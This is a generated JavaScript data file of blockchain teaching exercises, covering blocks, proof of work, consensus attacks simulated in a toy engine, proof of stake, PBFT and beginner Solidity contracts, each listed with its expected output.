// Made by build.mjs from content/
// The list of the examples and exercises for the website
export const labs = [
 {
  "id": "c-first",
  "group": "Blocks",
  "name": "Three blocks",
  "note": "Each block carries the hash of the one before. Press a block and look at its six fields.",
  "code": "difficulty 12\nreward 50\n\nblock by Asha\n\nblock by Bela\nAsha -> Bela 20 fee 1\nAsha -> Chirag 5\n\nblock by Asha\nBela -> Chirag 30\nnote \"Degree certificate 4711\"\n",
  "input": "",
  "out": "Block 1 by Asha\n  previous 0000000000000000…\n  root     6df907218f64ccbb…\n  nonce    7723\n  hash     0006a96882e136ce…\n  0. reward for Asha\n  valid\nBlock 2 by Bela\n  previous 0006a96882e136ce…\n  root     dd3a7842b05d8449…\n  nonce    22460\n  hash     0003fe021b709efe…\n  0. reward for Bela\n  1. Asha → Bela 20 (fee 1)\n  2. Asha → Chirag 5\n  valid\nBlock 3 by Asha\n  previous 0003fe021b709efe…\n  root     1bde847ccc8b2735…\n  nonce    5461\n  hash     00064c31ec5379d9…\n  0. reward for Asha\n  1. Bela → Chirag 30\n  2. note \"Degree certificate 4711\"\n  valid\n\nBalances: Chirag 35, Asha 74, Bela 41\n"
 },
 {
  "id": "c-change",
  "group": "Blocks",
  "name": "One payment is changed",
  "note": "Mallory changes an old payment. Which checks notice it, and in which block?",
  "code": "difficulty 12\nblock by Asha\nblock by Bela\nAsha -> Bela 20\nblock by Chirag\nBela -> Shop 10\nblock by Asha\n\nchange 2.1 to Asha -> Mallory 20\n",
  "input": "",
  "out": "Block 1 by Asha\n  previous 0000000000000000…\n  root     6df907218f64ccbb…\n  nonce    7723\n  hash     0006a96882e136ce…\n  0. reward for Asha\n  valid\nBlock 2 by Bela\n  previous 0006a96882e136ce…\n  root     036f2ea20baf6c06…\n  nonce    3770\n  hash     000789d6b07a6a45…\n  0. reward for Bela\n  1. Asha → Mallory 20\n  REFUSED: The header says 036f2ea20baf…, the payments give b4560aff569d….\n  REFUSED: The signature doesn't fit this payment. Something was changed after signing.\nBlock 3 by Chirag\n  previous 000789d6b07a6a45…\n  root     770e628cfa272a65…\n  nonce    432\n  hash     000273342015f3a1…\n  0. reward for Chirag\n  1. Bela → Shop 10\n  valid\nBlock 4 by Asha\n  previous 000273342015f3a1…\n  root     b9edb422ba7255ba…\n  nonce    180\n  hash     000040d9626fb1dd…\n  0. reward for Asha\n  valid\n\nBalances: Asha 100, Shop 10, Bela 40, Chirag 50\n"
 },
 {
  "id": "c-remine",
  "group": "Blocks",
  "name": "Changed and mined again",
  "note": "Now the work and all links are right again. Only the signature still gives Mallory away.",
  "code": "difficulty 12\nblock by Asha\nblock by Bela\nAsha -> Bela 20\nblock by Chirag\nblock by Asha\n\nchange 2.1 to Asha -> Mallory 20\nmine again 2-4\n",
  "input": "",
  "out": "Block 1 by Asha\n  previous 0000000000000000…\n  root     6df907218f64ccbb…\n  nonce    7723\n  hash     0006a96882e136ce…\n  0. reward for Asha\n  valid\nBlock 2 by Bela\n  previous 0006a96882e136ce…\n  root     b4560aff569d8049…\n  nonce    760\n  hash     00070449c8a8c718…\n  0. reward for Bela\n  1. Asha → Mallory 20\n  REFUSED: The signature doesn't fit this payment. Something was changed after signing.\nBlock 3 by Chirag\n  previous 00070449c8a8c718…\n  root     d1491345e8bc5cf5…\n  nonce    18\n  hash     000cee8f9f63b290…\n  0. reward for Chirag\n  valid\nBlock 4 by Asha\n  previous 000cee8f9f63b290…\n  root     b9edb422ba7255ba…\n  nonce    4263\n  hash     0008ae78a8d41ebc…\n  0. reward for Asha\n  valid\n\nBalances: Asha 100, Bela 50, Chirag 50\n"
 },
 {
  "id": "c-note",
  "group": "Blocks",
  "name": "A note can be changed, if you do all the work again",
  "note": "A note has no owner who could complain. Only the work protects it. Compare the tries with the difficulty.",
  "code": "difficulty 13\nblock by Asha\nnote \"Bela Rao, 8.4\"\nblock by Bela\nblock by Chirag\nblock by Asha\n\nchange 1.1 to note \"Bela Rao, 9.4\"\nmine again 1-4\n",
  "input": "",
  "out": "Block 1 by Asha\n  previous 0000000000000000…\n  root     2859bc53ae6898e1…\n  nonce    2471\n  hash     000659c2651edb13…\n  0. reward for Asha\n  1. note \"Bela Rao, 9.4\"\n  valid\nBlock 2 by Bela\n  previous 000659c2651edb13…\n  root     43bd733fae2a3e9c…\n  nonce    7428\n  hash     0007a65791afe579…\n  0. reward for Bela\n  valid\nBlock 3 by Chirag\n  previous 0007a65791afe579…\n  root     d1491345e8bc5cf5…\n  nonce    9103\n  hash     000625d1643bc2b5…\n  0. reward for Chirag\n  valid\nBlock 4 by Asha\n  previous 000625d1643bc2b5…\n  root     b9edb422ba7255ba…\n  nonce    2747\n  hash     00024bb5a6298036…\n  0. reward for Asha\n  valid\n\nBalances: Asha 100, Bela 50, Chirag 50\n"
 },
 {
  "id": "c-difficulty",
  "group": "Work",
  "name": "One bit more, twice the work",
  "note": "Compare the number of tries in each block. The average is 2 to the power of the difficulty.",
  "code": "difficulty 8\nblock by Asha\ndifficulty 10\nblock by Asha\ndifficulty 12\nblock by Asha\ndifficulty 14\nblock by Asha\ndifficulty 16\nblock by Asha\n",
  "input": "",
  "out": "Block 1 by Asha\n  previous 0000000000000000…\n  root     6df907218f64ccbb…\n  nonce    296\n  hash     002d1267609e46e4…\n  0. reward for Asha\n  valid\nBlock 2 by Asha\n  previous 002d1267609e46e4…\n  root     a2a3ff684590cdfd…\n  nonce    605\n  hash     0023256ca68cef32…\n  0. reward for Asha\n  valid\nBlock 3 by Asha\n  previous 0023256ca68cef32…\n  root     c595914011eaafcf…\n  nonce    3795\n  hash     00007e05c75be6d0…\n  0. reward for Asha\n  valid\nBlock 4 by Asha\n  previous 00007e05c75be6d0…\n  root     b9edb422ba7255ba…\n  nonce    10667\n  hash     0002ceb8b78cf729…\n  0. reward for Asha\n  valid\nBlock 5 by Asha\n  previous 0002ceb8b78cf729…\n  root     58a30eb32720442f…\n  nonce    185232\n  hash     00007c0c1536d98e…\n  0. reward for Asha\n  valid\n\nBalances: Asha 250\n"
 },
 {
  "id": "c-merkle",
  "group": "Work",
  "name": "Eight entries and one root",
  "note": "The tab Merkle tree shows how three hashes prove that a payment is in the block.",
  "code": "difficulty 12\nblock by Asha\nblock by Asha\nblock by Bela\nAsha -> Bela 5\nAsha -> Chirag 5\nAsha -> Divya 5\nAsha -> Esha 5\nAsha -> Farid 5\nAsha -> Shop 5\nnote \"seven entries and the reward\"\n",
  "input": "",
  "out": "Block 1 by Asha\n  previous 0000000000000000…\n  root     6df907218f64ccbb…\n  nonce    7723\n  hash     0006a96882e136ce…\n  0. reward for Asha\n  valid\nBlock 2 by Asha\n  previous 0006a96882e136ce…\n  root     a2a3ff684590cdfd…\n  nonce    6402\n  hash     0004f25825b2f51d…\n  0. reward for Asha\n  valid\nBlock 3 by Bela\n  previous 0004f25825b2f51d…\n  root     994fe564fb920dae…\n  nonce    1304\n  hash     0001c698594ad674…\n  0. reward for Bela\n  1. Asha → Bela 5\n  2. Asha → Chirag 5\n  3. Asha → Divya 5\n  4. Asha → Esha 5\n  5. Asha → Farid 5\n  6. Asha → Shop 5\n  7. note \"seven entries and the reward\"\n  valid\n\nBalances: Bela 55, Chirag 5, Divya 5, Esha 5, Farid 5, Asha 70, Shop 5\n"
 },
 {
  "id": "c-utxo",
  "group": "Payments",
  "name": "Coins are outputs",
  "note": "Asha owns 50 and pays 20. The rest comes back to her as a new output, like change in a shop.",
  "code": "difficulty 12\nblock by Asha\nblock by Bela\nAsha -> Shop 20\nblock by Bela\nAsha -> Shop 25 fee 2\nblock by Chirag\nBela -> Shop 60\n",
  "input": "",
  "out": "Block 1 by Asha\n  previous 0000000000000000…\n  root     6df907218f64ccbb…\n  nonce    7723\n  hash     0006a96882e136ce…\n  0. reward for Asha\n  valid\nBlock 2 by Bela\n  previous 0006a96882e136ce…\n  root     44c240f5e38cbe74…\n  nonce    7123\n  hash     000936b0637cb2c6…\n  0. reward for Bela\n  1. Asha → Shop 20\n  valid\nBlock 3 by Bela\n  previous 000936b0637cb2c6…\n  root     3216d4d025bf3256…\n  nonce    2362\n  hash     00007d69ed765b77…\n  0. reward for Bela\n  1. Asha → Shop 25 (fee 2)\n  valid\nBlock 4 by Chirag\n  previous 00007d69ed765b77…\n  root     76577b9885abcc44…\n  nonce    2205\n  hash     000e82ce8390c885…\n  0. reward for Chirag\n  1. Bela → Shop 60\n  valid\n\nBalances: Shop 105, Asha 3, Bela 42, Chirag 50\n"
 },
 {
  "id": "c-steal",
  "group": "Payments",
  "name": "A payment with the wrong key",
  "note": "Mallory writes \"Bela pays me\", but can only sign with her own key.",
  "code": "difficulty 12\nblock by Bela\nblock by Mallory\nsteal Bela -> Mallory 50\n",
  "input": "",
  "out": "Block 1 by Bela\n  previous 0000000000000000…\n  root     3ff9e00db2be4186…\n  nonce    2626\n  hash     0003ec49cd94d23d…\n  0. reward for Bela\n  valid\nBlock 2 by Mallory\n  previous 0003ec49cd94d23d…\n  root     9f75f404f59ecc1e…\n  nonce    9293\n  hash     000e61009131a6ac…\n  0. reward for Mallory\n  1. Bela → Mallory 50\n  REFUSED: The output belongs to Bela, but the key of Mallory was used.\n\nBalances: Bela 50, Mallory 50\n"
 },
 {
  "id": "c-twice",
  "group": "Payments",
  "name": "The same coin twice",
  "note": "Asha pays the shop, and later once more with the same output.",
  "code": "difficulty 12\nblock by Asha\nblock by Bela\nAsha -> Shop 50\nblock by Bela\nagain Asha -> Chirag 50\n",
  "input": "",
  "out": "Block 1 by Asha\n  previous 0000000000000000…\n  root     6df907218f64ccbb…\n  nonce    7723\n  hash     0006a96882e136ce…\n  0. reward for Asha\n  valid\nBlock 2 by Bela\n  previous 0006a96882e136ce…\n  root     6b91448eafa58a97…\n  nonce    983\n  hash     000e66fb35f28d1d…\n  0. reward for Bela\n  1. Asha → Shop 50\n  valid\nBlock 3 by Bela\n  previous 000e66fb35f28d1d…\n  root     57a7bf787f9e970c…\n  nonce    4720\n  hash     0005f141b9341af6…\n  0. reward for Bela\n  1. Asha → Chirag 50\n  REFUSED: This output was already spent in block 2, entry 1. That is a double spend.\n\nBalances: Shop 50, Bela 100\n"
 },
 {
  "id": "c-more",
  "group": "Payments",
  "name": "More than there is",
  "note": "Only 50 goes in and 500 comes out.",
  "code": "difficulty 12\nblock by Asha\nblock by Bela\nmore Asha -> Shop 500\n",
  "input": "",
  "out": "Block 1 by Asha\n  previous 0000000000000000…\n  root     6df907218f64ccbb…\n  nonce    7723\n  hash     0006a96882e136ce…\n  0. reward for Asha\n  valid\nBlock 2 by Bela\n  previous 0006a96882e136ce…\n  root     d13444fe4871832d…\n  nonce    466\n  hash     00079bb6bf6ab2a7…\n  0. reward for Bela\n  1. Asha → Shop 500\n  REFUSED: It pays out 500, but only 50 goes in.\n\nBalances: Asha 50, Bela 50\n"
 },
 {
  "id": "c-greedy",
  "group": "Payments",
  "name": "A miner takes too much",
  "note": "The other nodes check the reward too.",
  "code": "difficulty 12\nreward 50\nblock by Asha\nblock by Mallory takes 90\nAsha -> Bela 10 fee 2\n",
  "input": "",
  "out": "Block 1 by Asha\n  previous 0000000000000000…\n  root     6df907218f64ccbb…\n  nonce    7723\n  hash     0006a96882e136ce…\n  0. reward for Asha\n  valid\nBlock 2 by Mallory\n  previous 0006a96882e136ce…\n  root     bb0c5eaae68e7401…\n  nonce    4440\n  hash     000e237967fffbf7…\n  0. reward for Mallory\n  1. Asha → Bela 10 (fee 2)\n  REFUSED: The miner takes 90. Allowed are 50 and the fees 2.\n\nBalances: Bela 10, Asha 38, Mallory 90\n"
 },
 {
  "id": "c-delete",
  "group": "Payments",
  "name": "A payment disappears",
  "note": "Without it the Merkle root is different.",
  "code": "difficulty 12\nblock by Asha\nblock by Bela\nAsha -> Shop 20\nAsha -> Chirag 3\nblock by Chirag\ndelete 2.1\n",
  "input": "",
  "out": "Block 1 by Asha\n  previous 0000000000000000…\n  root     6df907218f64ccbb…\n  nonce    7723\n  hash     0006a96882e136ce…\n  0. reward for Asha\n  valid\nBlock 2 by Bela\n  previous 0006a96882e136ce…\n  root     8be989de91be53f3…\n  nonce    7775\n  hash     0005da605e450284…\n  0. reward for Bela\n  1. Asha → Chirag 3\n  REFUSED: The header says 8be989de91be…, the payments give 9138dd84b9d4….\n  REFUSED: It spends an output that doesn't exist in this chain.\nBlock 3 by Chirag\n  previous 0005da605e450284…\n  root     d1491345e8bc5cf5…\n  nonce    1733\n  hash     000ce28a929939a6…\n  0. reward for Chirag\n  valid\n\nBalances: Asha 50, Bela 50, Chirag 50\n"
 },
 {
  "id": "c-day",
  "group": "Payments",
  "name": "A day in the life of a small currency",
  "note": "Follow the money of each person in the tab Money.",
  "code": "difficulty 11\nreward 25\nblock by Asha\nblock by Bela\nAsha -> Divya 10\nblock by Asha\nBela -> Shop 12 fee 1\nDivya -> Shop 4\nblock by Chirag\nShop -> Farmer 9 fee 1\nAsha -> Bela 3\nblock by Chirag\nChirag -> Shop 20\nFarmer -> Asha 5\n",
  "input": "",
  "out": "Block 1 by Asha\n  previous 0000000000000000…\n  root     997626b4fb703c88…\n  nonce    3127\n  hash     0006909f2d966278…\n  0. reward for Asha\n  valid\nBlock 2 by Bela\n  previous 0006909f2d966278…\n  root     f161e44136f5c17d…\n  nonce    2918\n  hash     00097e9a31fb3d92…\n  0. reward for Bela\n  1. Asha → Divya 10\n  valid\nBlock 3 by Asha\n  previous 00097e9a31fb3d92…\n  root     c428580839ad3878…\n  nonce    1934\n  hash     001bd0009c4de248…\n  0. reward for Asha\n  1. Bela → Shop 12 (fee 1)\n  2. Divya → Shop 4\n  valid\nBlock 4 by Chirag\n  previous 001bd0009c4de248…\n  root     15599517521906a9…\n  nonce    2071\n  hash     0001eafca228e17e…\n  0. reward for Chirag\n  1. Shop → Farmer 9 (fee 1)\n  2. Asha → Bela 3\n  valid\nBlock 5 by Chirag\n  previous 0001eafca228e17e…\n  root     ef2a240637090de5…\n  nonce    1479\n  hash     00067910701d6447…\n  0. reward for Chirag\n  1. Chirag → Shop 20\n  2. Farmer → Asha 5\n  valid\n\nBalances: Bela 15, Shop 26, Divya 6, Asha 43, Chirag 31, Farmer 4\n"
 },
 {
  "id": "n-start",
  "group": "Proof of work",
  "name": "Four miners, one chain",
  "note": "Each node hears of a new block a little later. Move the slider and see who knows what.",
  "code": "kind pow\nAsha 25\nBela 25\nChirag 25\nDivya 25\ndelay 1\nblock every 60\nrun 1500\nseed 4\n",
  "input": "",
  "out": "Blocks in the common chain: 24\nThrown away: 0\nAsha: 25 % power, 7 blocks\nBela: 25 % power, 4 blocks\nChirag: 25 % power, 6 blocks\nDivya: 25 % power, 7 blocks\n"
 },
 {
  "id": "n-fork",
  "group": "Proof of work",
  "name": "Forks by accident",
  "note": "The news needs 20 seconds and a block comes every 60. Two miners often find a block at the same time.",
  "code": "kind pow\nAsha 25\nBela 25\nChirag 25\nDivya 25\ndelay 20\nblock every 60\nrun 2400\nseed 3\n",
  "input": "",
  "out": "Blocks in the common chain: 38\nThrown away: 11\nAsha: 25 % power, 10 blocks\nBela: 25 % power, 7 blocks\nChirag: 25 % power, 11 blocks\nDivya: 25 % power, 10 blocks\n"
 },
 {
  "id": "n-fast",
  "group": "Proof of work",
  "name": "Why not a block every second?",
  "note": "More than a third of the work is thrown away. That is why Bitcoin takes ten minutes.",
  "code": "kind pow\nAsha 25\nBela 25\nChirag 25\nDivya 25\ndelay 5\nblock every 4\nrun 240\nseed 2\n",
  "input": "",
  "out": "Blocks in the common chain: 36\nThrown away: 20\nAsha: 25 % power, 9 blocks\nBela: 25 % power, 7 blocks\nChirag: 25 % power, 8 blocks\nDivya: 25 % power, 12 blocks\n"
 },
 {
  "id": "n-cut",
  "group": "Proof of work",
  "name": "The cable is cut",
  "note": "For ten minutes there are two chains. Then one of them is thrown away, with all its payments.",
  "code": "kind pow\nAsha 30\nBela 30\nChirag 20\nDivya 20\ndelay 3\nblock every 60\nrun 2400\ncut 600-1500: Asha Bela\nseed 1\n",
  "input": "",
  "out": "Blocks in the common chain: 27\nThrown away: 6\nAsha: 30 % power, 3 blocks\nBela: 30 % power, 6 blocks\nChirag: 20 % power, 11 blocks\nDivya: 20 % power, 7 blocks\n"
 },
 {
  "id": "n-double",
  "group": "Attacks on proof of work",
  "name": "A double spend",
  "note": "Mallory first mines in secret, then pays. The shop waits for 2 confirmations.",
  "code": "kind pow\nAsha 35\nBela 30\nMallory 35\ndelay 1\nblock every 60\nrun 6000\ndouble spend by Mallory after 2\nseed 1\n",
  "input": "",
  "out": "Blocks in the common chain: 98\nThrown away: 3\nAsha: 35 % power, 27 blocks\nBela: 30 % power, 30 blocks\nMallory: 35 % power, 41 blocks\nThe double spend succeeded.\n"
 },
 {
  "id": "n-wait",
  "group": "Attacks on proof of work",
  "name": "Six confirmations",
  "note": "The same attacker, but the shop is patient. Compare 1000 runs with the formula.",
  "code": "kind pow\nAsha 50\nBela 25\nMallory 25\ndelay 1\nblock every 60\nrun 12000\ndouble spend by Mallory after 6\nseed 1\n",
  "input": "",
  "out": "Blocks in the common chain: 144\nThrown away: 1\nAsha: 50 % power, 96 blocks\nBela: 25 % power, 48 blocks\nMallory: 25 % power, 0 blocks\nThe double spend failed.\n"
 },
 {
  "id": "n-51",
  "group": "Attacks on proof of work",
  "name": "More than half",
  "note": "With 55 % Mallory wins sooner or later, however long the shop waits.",
  "code": "kind pow\nAsha 25\nBela 20\nMallory 55\ndelay 1\nblock every 60\nrun 20000\ndouble spend by Mallory after 6\nseed 3\n",
  "input": "",
  "out": "Blocks in the common chain: 346\nThrown away: 9\nAsha: 25 % power, 90 blocks\nBela: 20 % power, 70 blocks\nMallory: 55 % power, 186 blocks\nThe double spend succeeded.\n"
 },
 {
  "id": "n-selfish",
  "group": "Attacks on proof of work",
  "name": "Selfish mining",
  "note": "Mallory keeps blocks secret and lets the others work for nothing. With 40 % of the power she gets more than 40 % of the blocks.",
  "code": "kind pow\nAsha 15\nBela 15\nChirag 15\nDivya 15\nMallory 40 selfish\ndelay 1\nblock every 60\nrun 12000\nseed 3\n",
  "input": "",
  "out": "Blocks in the common chain: 141\nThrown away: 59\nAsha: 15 % power, 24 blocks\nBela: 15 % power, 12 blocks\nChirag: 15 % power, 22 blocks\nDivya: 15 % power, 12 blocks\nMallory: 40 % power, 71 blocks\n"
 },
 {
  "id": "n-selfish-small",
  "group": "Attacks on proof of work",
  "name": "Too small for selfish mining",
  "note": "With 20 % it doesn't pay. Run it many times and look at her share.",
  "code": "kind pow\nAsha 20\nBela 20\nChirag 20\nDivya 20\nMallory 20 selfish\ndelay 1\nblock every 60\nrun 12000\nseed 2\n",
  "input": "",
  "out": "Blocks in the common chain: 160\nThrown away: 31\nAsha: 20 % power, 44 blocks\nBela: 20 % power, 29 blocks\nChirag: 20 % power, 32 blocks\nDivya: 20 % power, 37 blocks\nMallory: 20 % power, 18 blocks\n"
 },
 {
  "id": "n-pos",
  "group": "Proof of stake",
  "name": "Proof of stake with finality",
  "note": "A lottery by stake chooses the leader of each slot. After two rounds of votes a checkpoint is final.",
  "code": "kind pos\nAsha 25\nBela 25\nChirag 25\nDivya 25\nslot 12\ndelay 1\nrun 480\nseed 3\n",
  "input": "",
  "out": "Blocks in the common chain: 40\nThrown away: 0\nAsha: 25 % stake, 14 blocks\nBela: 25 % stake, 5 blocks\nChirag: 25 % stake, 12 blocks\nDivya: 25 % stake, 9 blocks\nFinal up to block 33 of 40\n"
 },
 {
  "id": "n-pos-off",
  "group": "Proof of stake",
  "name": "One of four is asleep",
  "note": "75 % still vote. That is more than two thirds, so everything goes on.",
  "code": "kind pos\nAsha 25\nBela 25\nChirag 25\nDivya 25 offline\nslot 12\nrun 600\nseed 3\n",
  "input": "",
  "out": "Blocks in the common chain: 39\nThrown away: 0\nAsha: 25 % stake, 13 blocks\nBela: 25 % stake, 12 blocks\nChirag: 25 % stake, 14 blocks\nDivya: 25 % stake, 0 blocks\nFinal up to block 32 of 39\n"
 },
 {
  "id": "n-pos-half",
  "group": "Proof of stake",
  "name": "Too many are asleep",
  "note": "The chain grows, but nothing becomes final any more. Growing is liveness, final is safety.",
  "code": "kind pos\nAsha 30\nBela 30\nChirag 20 offline\nDivya 20 offline\nslot 12\nrun 600\nseed 3\n",
  "input": "",
  "out": "Blocks in the common chain: 30\nThrown away: 0\nAsha: 30 % stake, 12 blocks\nBela: 30 % stake, 18 blocks\nChirag: 20 % stake, 0 blocks\nDivya: 20 % stake, 0 blocks\nFinal up to block 0 of 30\n"
 },
 {
  "id": "n-pos-twice",
  "group": "Proof of stake",
  "name": "Voting for both sides",
  "note": "Mallory builds and votes twice. Her stake is taken away.",
  "code": "kind pos\nAsha 30\nBela 25\nChirag 25\nMallory 20 votes-twice\nslot 12\nrun 600\nseed 6\n",
  "input": "",
  "out": "Blocks in the common chain: 50\nThrown away: 1\nAsha: 30 % stake, 15 blocks\nBela: 25 % stake, 18 blocks\nChirag: 25 % stake, 16 blocks\nMallory: 20 % stake, 1 blocks\nFinal up to block 41 of 50\nMallory lost the stake\n"
 },
 {
  "id": "n-pos-nothing",
  "group": "Proof of stake",
  "name": "Nothing at stake",
  "note": "The same without punishment. Voting for every branch costs nothing.",
  "code": "kind pos\nAsha 30\nBela 25\nChirag 25\nMallory 20 votes-twice\nno slashing\nslot 12\nrun 600\nseed 6\n",
  "input": "",
  "out": "Blocks in the common chain: 50\nThrown away: 7\nAsha: 30 % stake, 19 blocks\nBela: 25 % stake, 14 blocks\nChirag: 25 % stake, 10 blocks\nMallory: 20 % stake, 7 blocks\nFinal up to block 41 of 50\n"
 },
 {
  "id": "n-pos-cut",
  "group": "Proof of stake",
  "name": "The network is cut in two halves",
  "note": "Neither side has two thirds. Blocks go on, final checkpoints wait until the cable is repaired.",
  "code": "kind pos\nAsha 25\nBela 25\nChirag 25\nDivya 25\nslot 12\ncut 120-420: Asha Bela\nrun 720\nseed 3\n",
  "input": "",
  "out": "Blocks in the common chain: 49\nThrown away: 11\nAsha: 25 % stake, 9 blocks\nBela: 25 % stake, 10 blocks\nChirag: 25 % stake, 19 blocks\nDivya: 25 % stake, 11 blocks\nFinal up to block 42 of 49\n"
 },
 {
  "id": "n-hybrid",
  "group": "Proof of stake",
  "name": "Proof of work with votes of the owners",
  "note": "Miners build the blocks. Every fourth block is made final by votes, and then nobody can go back behind it.",
  "code": "kind hybrid\nAsha 25\nBela 25\nChirag 25\nDivya 25\ndelay 10\nblock every 40\nrun 1600\nseed 7\n",
  "input": "",
  "out": "Blocks in the common chain: 39\nThrown away: 7\nAsha: 25 % power, 6 blocks\nBela: 25 % power, 7 blocks\nChirag: 25 % power, 14 blocks\nDivya: 25 % power, 12 blocks\n"
 },
 {
  "id": "n-pbft",
  "group": "Byzantine agreement",
  "name": "PBFT: four nodes, three steps",
  "note": "Pre-prepare, prepare, commit. Each node waits for 3 equal messages.",
  "code": "kind pbft\nAsha\nBela\nChirag\nDivya\nrequests 1\ndelay 2\nrun 200\n",
  "input": "",
  "out": "Asha: request 1 decided as \"request 1\"\nBela: request 1 decided as \"request 1\"\nChirag: request 1 decided as \"request 1\"\nDivya: request 1 decided as \"request 1\"\nAll honest nodes agree.\nMessages: 24\n"
 },
 {
  "id": "n-pbft-silent",
  "group": "Byzantine agreement",
  "name": "The leader is silent",
  "note": "After a timeout the others choose a new leader. This is a view change.",
  "code": "kind pbft\nMallory silent\nBela\nChirag\nDivya\nrequests 1\ndelay 2\nrun 300\n",
  "input": "",
  "out": "Mallory (silent): -\nBela: request 1 decided as \"request 1\"\nChirag: request 1 decided as \"request 1\"\nDivya: request 1 decided as \"request 1\"\nAll honest nodes agree.\nMessages: 30\n"
 },
 {
  "id": "n-pbft-liar",
  "group": "Byzantine agreement",
  "name": "The leader lies",
  "note": "Mallory tells two halves two different things. With 4 nodes nobody falls for it.",
  "code": "kind pbft\nMallory lying\nBela\nChirag\nDivya\nrequests 1\ndelay 2\nrun 300\n",
  "input": "",
  "out": "Mallory (lying): -\nBela: request 1 decided as \"request 1\"\nChirag: request 1 decided as \"request 1\"\nDivya: request 1 decided as \"request 1\"\nAll honest nodes agree.\nMessages: 29\n"
 },
 {
  "id": "n-pbft-two",
  "group": "Byzantine agreement",
  "name": "Two liars among four",
  "note": "Now honest nodes decide for different things. More than a third is too much.",
  "code": "kind pbft\nMallory lying\nBela\nChirag\nEve lying\nrequests 1\ndelay 2\nrun 300\n",
  "input": "",
  "out": "Mallory (lying): -\nBela: request 1 decided as \"request 1\"\nChirag: request 1 decided as \"request 1 (forged)\"\nEve (lying): -\nHonest nodes disagree.\nMessages: 23\n"
 },
 {
  "id": "n-pbft-three",
  "group": "Byzantine agreement",
  "name": "Why three nodes are not enough",
  "note": "One liar among three. Either they must be satisfied with 2 messages and can be cheated, or they need 3 and one silent node stops them.",
  "code": "kind pbft\nMallory lying\nBela\nChirag\nrequests 1\ndelay 2\nrun 300\n",
  "input": "",
  "out": "Mallory (lying): -\nBela: request 1 decided as \"request 1\"\nChirag: request 1 decided as \"request 1 (forged)\"\nHonest nodes disagree.\nMessages: 14\n"
 },
 {
  "id": "n-pbft-seven",
  "group": "Byzantine agreement",
  "name": "Seven nodes stand two liars",
  "note": "7 = 3 · 2 + 1. Count the messages: they grow with the square of the number of nodes.",
  "code": "kind pbft\nMallory lying\nBela\nChirag\nDivya\nEve lying\nFarid\nGita\nrequests 1\ndelay 2\nrun 400\n",
  "input": "",
  "out": "Mallory (lying): -\nBela: request 1 decided as \"request 1\"\nChirag: request 1 decided as \"request 1\"\nDivya: request 1 decided as \"request 1\"\nEve (lying): -\nFarid: request 1 decided as \"request 1\"\nGita: request 1 decided as \"request 1\"\nAll honest nodes agree.\nMessages: 92\n"
 },
 {
  "id": "s-store",
  "group": "First contracts",
  "name": "A number that stays",
  "note": "A state variable lives in the storage of the contract. Everybody can read it, and writing costs gas.",
  "code": "contract Store {\n    uint public number;\n\n    function set(uint n) public {\n        number = n;\n    }\n}\n",
  "input": "Asha: deploy Store\nAsha: Store.set(42)\nBela: Store.set(7)\nBela: Store.number()\n",
  "out": "Asha: deploy Store\n   ok, 117035 gas\nAsha: Store.set(42)\n   ok, 43696 gas\nBela: Store.set(7)\n   ok, 26596 gas\nBela: Store.number()\n   free, gives 7\n"
 },
 {
  "id": "s-counter",
  "group": "First contracts",
  "name": "A counter that can't go below zero",
  "note": "Since version 0.8 a result that is too small or too large stops the call. Press the last line.",
  "code": "contract Counter {\n    uint8 public count;\n\n    function up() public { count += 1; }\n    function down() public { count -= 1; }\n}\n",
  "input": "Asha: deploy Counter\nAsha: Counter.up()\nAsha: Counter.down()\nAsha: Counter.down()\n",
  "out": "Asha: deploy Counter\n   ok, 160715 gas\nAsha: Counter.up()\n   ok, 43713 gas\nAsha: Counter.down()\n   ok, 21835 gas\nAsha: Counter.down()\n   FAILED: Panic: a result is too large or too small\n"
 },
 {
  "id": "s-owner",
  "group": "First contracts",
  "name": "Only the owner may do this",
  "note": "msg.sender is whoever calls. The constructor runs only once.",
  "code": "contract Notice {\n    address public owner;\n    string public text = \"No class today\";\n\n    constructor() { owner = msg.sender; }\n\n    modifier onlyOwner() {\n        require(msg.sender == owner, \"You are not the owner\");\n        _;\n    }\n\n    function change(string memory t) public onlyOwner { text = t; }\n}\n",
  "input": "Asha: deploy Notice\nAsha: Notice.change(\"Exam on Monday\")\nMallory: Notice.change(\"Exam cancelled\")\nBela: Notice.text()\n",
  "out": "Asha: deploy Notice\n   ok, 542245 gas\nAsha: Notice.change(\"Exam on Monday\")\n   ok, 30375 gas\nMallory: Notice.change(\"Exam cancelled\")\n   FAILED: You are not the owner\nBela: Notice.text()\n   free, gives \"Exam on Monday\"\n"
 },
 {
  "id": "s-marks",
  "group": "First contracts",
  "name": "Marks with a mapping and a struct",
  "note": "A mapping has no length and no list of its keys. Look at the storage: the place is a hash.",
  "code": "contract Marks {\n    struct Student { string name; uint8 marks; bool known; }\n    mapping(uint => Student) public students;\n    address teacher = msg.sender;\n\n    function enter(uint roll, string memory name, uint8 marks) public {\n        require(msg.sender == teacher, \"Only the teacher\");\n        require(marks <= 100, \"Not more than 100\");\n        students[roll] = Student(name, marks, true);\n    }\n\n    function passed(uint roll) public view returns (bool) {\n        require(students[roll].known, \"No such roll number\");\n        return students[roll].marks >= 40;\n    }\n}\n",
  "input": "Asha: deploy Marks\nAsha: Marks.enter(101, \"Bela\", 72)\nAsha: Marks.enter(102, \"Chirag\", 31)\nBela: Marks.passed(101)\nChirag: Marks.passed(102)\nChirag: Marks.enter(102, \"Chirag\", 90)\nChirag: Marks.passed(103)\n",
  "out": "Asha: deploy Marks\n   ok, 675326 gas\nAsha: Marks.enter(101, \"Bela\", 72)\n   ok, 70705 gas\nAsha: Marks.enter(102, \"Chirag\", 31)\n   ok, 70729 gas\nBela: Marks.passed(101)\n   free, gives true\nChirag: Marks.passed(102)\n   free, gives false\nChirag: Marks.enter(102, \"Chirag\", 90)\n   FAILED: Only the teacher\nChirag: Marks.passed(103)\n   FAILED: No such roll number\n"
 },
 {
  "id": "s-events",
  "group": "First contracts",
  "name": "Events for the outside world",
  "note": "An event is cheap and stays in the block, but no contract can read it.",
  "code": "contract Attendance {\n    event Present(address indexed student, uint day);\n    mapping(address => uint) public days_;\n\n    function here(uint day) public {\n        days_[msg.sender]++;\n        emit Present(msg.sender, day);\n    }\n}\n",
  "input": "Asha: deploy Attendance\nBela: Attendance.here(1)\nChirag: Attendance.here(1)\nBela: Attendance.here(2)\nBela: Attendance.days_(Bela)\n",
